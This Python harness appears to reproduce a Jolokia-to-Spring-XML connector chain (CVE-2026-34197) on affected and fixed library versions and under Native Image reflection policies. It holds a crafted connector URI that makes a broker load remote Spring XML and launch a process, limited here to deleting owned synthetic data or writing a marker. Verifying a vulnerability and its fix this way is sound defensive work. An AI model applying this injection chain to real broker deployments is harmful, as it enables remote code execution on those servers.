#!/usr/bin/env python3
"""Compare the reported authenticated Jolokia-to-Spring-XML connector chain."""

import argparse
import json
import os
from pathlib import Path
import secrets
import sys

from effects import prepare_target, selected_action, selected_xml, target_state

FIXTURE = Path(__file__).resolve().parent
SUPPORT = Path(__file__).resolve().parents[1] / 'support'
sys.path.insert(0, str(SUPPORT))
from local_xml import LocalXml
from published_chains import build, checked, compile_sources, digest, resolve, snapshot


def main():
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument('--output', type=Path, required=True)
    parser.add_argument('--java-home', type=Path, default=Path(os.environ['JAVA_HOME']) if os.environ.get('JAVA_HOME') else None)
    parser.add_argument('--java-only', '--hotspot-only', dest='hotspot_only', action='store_true', help='Run with the selected Java runtime; skip Native Image')
    parser.add_argument('--side', choices=['affected', 'fixed'], action='append')
    parser.add_argument('--policy', choices=['restricted', 'constructor', 'process-invocation'], action='append')
    parser.add_argument('--effect', choices=['delete', 'marker'], default='delete', help='Delete owned synthetic application data, or run the original marker payload')
    args = parser.parse_args()
    if args.java_home is None:
        parser.error('Set JAVA_HOME or --java-home')
    java_home = args.java_home.resolve()
    output = args.output.resolve()
    output.mkdir(parents=True, exist_ok=False, mode=0o700)
    target = output / ('owned-app-data' if args.effect == 'delete' else 'owned-selected.marker')
    credentials = output / 'fixture-credentials.txt'
    credentials.write_text('fixture-user\n' + secrets.token_urlsafe(24) + '\n')
    credentials.chmod(0o600)
    ordinary = (FIXTURE / 'inputs/ordinary.xml').read_bytes()
    probe = selected_xml(args.effect, target)
    (output / 'ordinary.xml').write_bytes(ordinary)
    (output / 'probe.xml').write_bytes(probe)
    dependencies = json.loads((FIXTURE / 'dependencies.json').read_text())
    locks = json.loads((FIXTURE / 'dependency-sha256.json').read_text())
    report = {'case': 'CVE-2026-34197', 'variants': {},
              'scope': 'Real authenticated Jolokia servlet, local JMX dispatch, broker connector/VM transport and runtime Spring XML; owned synthetic application-data deletion or original marker.',
              'effect': args.effect, 'owned_target': str(target),
              'effect_helper_sha256': digest(FIXTURE / 'effects.py'),
              'ordinary_metadata_sha256': digest(FIXTURE / 'metadata/ordinary/reachability-metadata.json'),
              'xml_helper_sha256': digest(SUPPORT / 'local_xml.py'),
              'shipped_access_policy_sha256': digest(FIXTURE / 'inputs/jolokia-access.xml')}

    with LocalXml({'/ordinary.xml': ordinary, '/probe.xml': probe}) as server:
        uri = 'static:(vm://fixture-selected?brokerConfig=xbean:' + server.base_url + '/probe.xml)'
        report['selected_connector_uri'] = uri
        for side in args.side or ('affected', 'fixed'):
            directory = output / side
            libraries = resolve(dependencies[side], directory, locks[side])
            classpath = compile_sources(FIXTURE, directory, java_home)
            main_class = 'investigation.JolokiaXmlChain'
            runtime_args = [server.base_url + '/ordinary.xml', uri, FIXTURE / 'inputs/jolokia-access.xml', credentials, target, args.effect]
            variant = {'dependencies': libraries, 'builds': {}, 'runs': {},
                       'java': checked([java_home / 'bin/java', '-version'], directory / 'java-version.log')['output'],
                       'xml': {p.name: digest(p) for p in (output / 'ordinary.xml', output / 'probe.xml')}}
            report['variants'][side] = variant

            def save():
                report['xml_requests'] = server.events.copy()
                snapshot(FIXTURE, output, java_home, report)

            def execute(label, command):
                for mode in ('normal', 'probe'):
                    target_before = prepare_target(target, args.effect)
                    before = len(server.events)
                    result = checked([*command, mode, *runtime_args], directory / (label + '-' + mode + '.log'), 90)
                    result['xml_requests'] = server.events[before:]
                    result['target_before'] = target_before
                    result['target_after'] = target_state(target)
                    result['selected_process'] = selected_action(args.effect, result['target_after'])
                    variant['runs'][label + '-' + mode] = result
                    save()
                    expected = side == 'affected' and mode == 'probe' and label in ('hotspot', 'process-invocation')
                    for control in ('DIRECT_PROCESS=true', 'ORDINARY_JMS_BEFORE=true', 'ORDINARY_RUNTIME_XML=true',
                                    'HTTP_anonymous=401', 'ORDINARY_JOLOKIA_MANAGEMENT=true',
                                    'ORDINARY_NETWORK_FORWARDING=true',
                                    'ORDINARY_JMS_AFTER=true', 'FAULT=' + str(expected).lower()):
                        assert control in result['output'], result['output'][-6000:]
                    assert result['selected_process'] == expected
                    if not expected:
                        assert result['target_after'] == target_before, 'Blocked or ordinary run changed the owned target'
                    requested = [event['path'] for event in result['xml_requests']]
                    assert '/ordinary.xml' in requested
                    if mode == 'probe' and side == 'affected':
                        assert '/probe.xml' in requested, requested
                    else:
                        assert '/probe.xml' not in requested, requested
                    if mode == 'probe' and side == 'affected' and label not in ('hotspot', 'process-invocation'):
                        member = 'java.lang.ProcessBuilder(java.util.List)' if label == 'restricted' else 'java.lang.ProcessBuilder.start()'
                        assert 'MissingReflectionRegistrationError' in result['output'] and member in result['output'], result['output'][-6000:]
                        result['blocked_member'] = member
                    save()
                    print(json.dumps({'side': side, 'runtime': label, 'mode': mode, 'selected_process': expected,
                                      'effect': args.effect, 'ordinary_controls': True, 'xml_fetches': len(requested)}), flush=True)

            java = [java_home / 'bin/java', '-Xmx384m', '-XX:ActiveProcessorCount=2', '-cp', classpath, main_class]
            execute('hotspot', java)
            if not args.hotspot_only:
                variant['native_image'] = checked([java_home / 'bin/native-image', '--version'], directory / 'native-version.log')['output']
                agent = directory / 'ordinary-agent'
                agent.mkdir()
                target_before = prepare_target(target, args.effect)
                variant['ordinary_collection'] = checked([java_home / 'bin/java', '-Xmx384m', '-XX:ActiveProcessorCount=2',
                    '-agentlib:native-image-agent=config-output-dir=' + str(agent), '-cp', classpath,
                    main_class, 'normal', *runtime_args], directory / 'ordinary-agent.log', 120)
                assert 'ORDINARY_JOLOKIA_MANAGEMENT=true' in variant['ordinary_collection']['output']
                assert 'ORDINARY_RUNTIME_XML=true' in variant['ordinary_collection']['output']
                assert 'FAULT=false' in variant['ordinary_collection']['output']
                assert target_state(target) == target_before
                variant['ordinary_metadata'] = {p.name: digest(p) for p in agent.glob('*.json')}
                save()
                flavors = args.policy or (['restricted', 'constructor', 'process-invocation'] if side == 'affected'
                                          else ['restricted', 'process-invocation'])
                for flavor in flavors:
                    binary, result = build(java_home, classpath, main_class, directory, agent,
                        FIXTURE / 'metadata' / (flavor + '.json'),
                        ('--enable-url-protocols=http', '--enable-monitoring=jmxserver', '-H:IncludeResources=META-INF/jolokia/.*'),
                        builder_heap='6g', metadata_directories=(FIXTURE / 'metadata/ordinary',))
                    variant['builds'][flavor] = result
                    save()
                    execute(flavor, [binary, '-Xmx384m', '-XX:ActiveProcessorCount=2', '-XX:MissingRegistrationReportingMode=Warn'])
            variant['class_sha256'] = {str(p.relative_to(directory / 'classes')): digest(p)
                                       for p in sorted((directory / 'classes').rglob('*.class'))}
            save()


if __name__ == '__main__':
    main()
